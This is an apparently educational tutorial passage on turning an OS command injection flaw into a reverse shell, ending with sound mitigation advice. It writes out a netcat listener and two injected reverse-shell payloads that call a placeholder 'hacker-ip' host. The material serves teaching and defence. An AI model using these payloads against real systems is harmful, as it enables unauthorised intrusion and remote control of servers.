# Elevating to a Reverse Shell

Executing a single command like `whoami` is good for a proof-of-concept, but real hackers want an interactive terminal where they can type commands freely without constantly sending HTTP requests. This is called a Reverse Shell.

**The Concept:**
Instead of the hacker connecting to the server (which is usually blocked by incoming firewalls), the hacker forces the server to connect *out* to the hacker's computer.

**The Exploit:**
1. The hacker sets up a listener on their own computer (e.g., using Netcat: `nc -lvnp 4444`). This waits for incoming connections.
2. The hacker finds an OS Command Injection vulnerability on the web server.
3. The hacker injects a payload designed to reach out to their IP address and pipe a bash terminal over the connection.
   Payload (using netcat): `; nc hacker-ip 4444 -e /bin/bash`
   Payload (using bash): `; bash -i >& /dev/tcp/hacker-ip/4444 0>&1`

4. The web server executes the command. It connects to the hacker's computer.
5. The hacker's netcat listener suddenly lights up with a prompt: `www-data@webserver:/var/www$`. The hacker now has full, interactive terminal access to the server.

**Where to Look (Golden Points):**
*   **The Arsenal:** Servers have different tools installed. If `nc` (netcat) doesn't work, try `python`, `perl`, `ruby`, or even `php` one-liners. Hackers keep a massive list of Reverse Shell payloads because you never know what tools the developer left installed on the server.

<br>

# Prevention / Mitigation
*   **Avoid Calling OS Commands:** The best defense is to never use functions like `system()`, `exec()`, or `os.popen()`. Use built-in language libraries instead (e.g., use a native Python library to ping an IP rather than calling the terminal's `ping` command).
*   **Strict Input Validation:** If you must pass user input to a command, validate it against a rigid whitelist of acceptable characters (e.g., strictly alphanumeric).
*   **Use Safe Execution APIs:** If calling a command is unavoidable, use secure APIs that do not invoke a shell. Pass the command and its arguments as an array of strings (e.g., `subprocess.run(['ping', '-c', '4', user_ip])`) so hackers cannot inject shell metacharacters like `;` or `|`.
